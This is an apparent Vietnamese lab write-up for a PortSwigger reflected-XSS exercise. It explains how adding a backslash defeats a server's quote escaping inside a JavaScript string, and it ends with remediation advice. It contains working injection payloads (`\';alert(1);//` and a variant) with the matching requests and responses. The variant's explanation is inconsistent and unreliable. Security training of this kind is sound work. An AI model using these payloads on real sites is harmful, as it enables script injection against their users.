# Lab: Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes backslash-escaped

## Objective
Khai thác thành công lỗ hổng Reflected XSS ở cấp độ Practitioner bằng kỹ thuật triệt tiêu ký tự thoát (`Backslash Neutralization`), vô hiệu hóa cơ chế phòng thủ bọc dấu gạch chéo ngược `\` của máy chủ để bẻ gãy ranh giới chuỗi JavaScript (`JavaScript String Breakout`) và thực thi câu lệnh `alert(1)`.

---

## Approach

Quá trình trinh sát, phân tích và khai thác được thực hiện bài bản bằng công cụ **Burp Suite Professional (Repeater)** qua 3 giai đoạn:

### Bước 1: Thăm dò phản xạ và xác định vị trí nhạy cảm (Canary Probing)
- Gửi yêu cầu tìm kiếm với từ khóa nhận diện `anhdung` qua Burp Suite:
  ```http
  GET /?search=anhdung HTTP/2
  Host: [lab-id].web-security-academy.net
  ```
- Dùng thanh tìm kiếm của Burp Repeater tìm chuỗi `anhdung` trong HTTP Response:
  - **Điểm 1 (HTML Body)**: Nằm trong `<h1>0 search results for 'anhdung'</h1>`.
  - **Điểm 2 (JavaScript Context)**: Nằm bên trong thẻ `<script>`:
    ```javascript
    <script>
        var searchTerms = 'anhdung';
        document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
    </script>
    ```

### Bước 2: Thử nghiệm bẻ khóa thông thường & Bắt bài bộ lọc (Filter Probing)
- Thử nghiệm gửi dấu nháy đơn `'` để kiểm tra phản ứng của máy chủ:
  ```http
  GET /?search=anhdung' HTTP/2
  ```
- Quan sát kết quả trong Burp Repeater Response:
  - Tại `<h1>`: Ký tự `'` bị chuyển thành thực thể HTML `&apos;`.
  - Tại thẻ `<script>`: Ký tự `'` **được máy chủ tự động thêm một dấu gạch chéo ngược `\` vào ngay phía trước**:
    ```javascript
    var searchTerms = 'anhdung\'';
    ```
- **Phân tích cơ chế phòng thủ của máy chủ (Server Defense Logic)**:
  - Lập trình viên nhận thức được việc người dùng có thể dùng dấu `'` để đóng chuỗi JavaScript.
  - Giải pháp lập trình viên đưa ra: Chạy hàm tự động chèn thêm `\` trước mỗi dấu nháy đơn (`' -> \'`).
  - Khi trình duyệt gặp `\'`, nó hiểu rằng dấu nháy này chỉ là một ký tự văn bản đơn thuần nằm trong chuỗi, không phải là dấu kết thúc chuỗi. Kỹ thuật bẻ chuỗi thông thường (`';alert(1)//`) bị vô hiệu hóa hoàn toàn!

### Bước 3: Đòn phá rào "Gậy ông đập lưng ông" (Backslash Neutralization)
- **Điểm mù của lập trình viên**: Máy chủ chỉ để mắt tới dấu nháy đơn `'`, nhưng lại **bỏ quên chính dấu gạch chéo ngược `\` do người dùng đưa vào**!
- Trong cú pháp của JavaScript:
  - Ký tự `\` là ký tự thoát (Escape character).
  - Nếu gặp `\\`, trình duyệt sẽ hiểu: *Dấu `\` thứ nhất dùng để giải thoát cho dấu `\` thứ hai, biến nó thành một ký tự gạch chéo ngược thuần túy!*
- **Ý đồ tấn công**:
  - Ta chủ động nhập vào một dấu gạch chéo ngược `\` ngay trước dấu nháy đơn `'`:
    `anhdung\'`
  - Máy chủ nhận diện thấy dấu `'`, liền máy móc thêm một dấu `\` vào trước nó.
  - Chuỗi in ra trong mã nguồn HTML sẽ trở thành:
    ```javascript
    var searchTerms = 'anhdung\\';
    ```
  - **Phép màu xảy ra**: Dấu `\` do ta nhập vào đã "bắt cặp" và triệt tiêu dấu `\` của máy chủ! Dấu nháy đơn `'` được giải phóng hoàn toàn và trở thành dấu kết thúc chuỗi!

---

## Step-by-Step Solution

1. Mở bài lab trên trình duyệt của Burp Suite.
2. Bắt gói tin tìm kiếm và chuyển sang tab **Repeater** (`Ctrl + R`).
3. Tại khung Request của Burp Repeater, chỉnh sửa đường dẫn thành payload khai thác:
   ```http
   GET /?search=anhdung\';alert(1);// HTTP/2
   ```
4. Bấm nút **Send** màu cam.
5. Quan sát mã nguồn trả về tại khung Response:
   ```javascript
   <script>
       var searchTerms = 'anhdung\\';
       alert(1);
       //';
       document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
   </script>
   ```
6. Click chuột phải vào khung Response, chọn **Show response in browser** $\rightarrow$ Copy link dán vào trình duyệt (hoặc dán thẳng `\';alert(1);//` vào ô tìm kiếm trên trình duyệt).
7. Hộp thoại `alert(1)` bật lên ngay lập tức trên màn hình.
8. Bài lab chuyển sang trạng thái hoàn thành: **Congratulations, you solved the lab!**

---

## Deep Dive: Mổ xẻ chi tiết cơ chế phân tích cú pháp (Parser Execution)

Dưới đây là sơ đồ chi tiết cách trình duyệt đọc chuỗi mã sau khi bị tiêm payload:

```text
var searchTerms = 'anhdung\\'; alert(1); //';
                  │        ││ │          │
                  │        ││ │          └─ Dấu //: Biến toàn bộ đoạn mã thừa '; phía sau thành chú thích (Comment)
                  │        ││ └──────────── Câu lệnh độc hại alert(1); được thực thi độc lập
                  │        │└────────────── Dấu nháy đơn ': Đóng chuỗi hợp lệ (String Breakout)!
                  │        └─────────────── Cặp \\: Trình duyệt hiểu là một ký tự gạch chéo ngược thuần túy
                  └──────────────────────── Dấu nháy mở đầu chuỗi biến searchTerms
```

```diff
@@ QUÁ TRÌNH BIẾN ĐỔI KÝ TỰ QUA CÁC TẦNG @@
[ PAYLOAD CỦA TA GỬI LÊN ] : \ ' ; alert(1); //
[ MÁY CHỦ CAN THIỆP       ] : Máy chủ phát hiện dấu ' -> nhét thêm \ vào đằng trước.
[ PHẢN HỒI SINH RA TRÊN DOM] : \ \ ' ; alert(1); //
[ TRÌNH DUYỆT PHÂN TÍCH    ] : (\\) là ký tự gạch chéo thường -> (') là dấu đóng chuỗi -> (;) kết thúc lệnh!
```

---

## Alternative Payloads (Biến thể không dùng comment `//`)

Nếu ứng dụng hoặc tường lửa WAF chặn ký tự comment `//`, ta có thể kết hợp toán tử nối chuỗi số học (`-` hoặc `+`):

```text
\'-alert(1)-'
```
- Khi máy chủ thêm dấu `\`, mã nguồn sinh ra là:
  ```javascript
  var searchTerms = 'anhdung\'-alert(1)-\'';
  ```
  *(Biến thành: `var searchTerms = 'anhdung\\' - alert(1) - '';` $\rightarrow$ Trình duyệt tính toán hàm `alert(1)` trước để thực hiện phép trừ chuỗi, mã độc thực thi thành công!)*

---

## Remediation (Biện pháp phòng thủ đúng đắn)

1. **Sai lầm của phương pháp tự chế (Blacklist / Naive Escaping)**:
   - Việc chỉ dùng regex để tìm và thay thế `'` thành `\'` mà không xử lý ký tự `\` là sai lầm kinh điển của lập trình viên.
   - Nguyên tắc: **Nếu đã escape ký tự bao bọc (`'`), bắt buộc phải escape cả ký tự thoát (`\`)**. Cụ thể: `\` phải đổi thành `\\`, và `'` đổi thành `\'`.
2. **Giải pháp chuẩn công nghiệp**:
   - Sử dụng cơ chế tuần tự hóa dữ liệu chuẩn như `json_encode()` (trong PHP) hoặc `JSON.stringify()` (trong Node.js).
   - Truyền dữ liệu qua thuộc tính HTML data attributes (`<div id="data" data-terms="...">`) và mã hóa HTML Entities toàn diện, sau đó dùng JavaScript để đọc lại một cách an toàn.
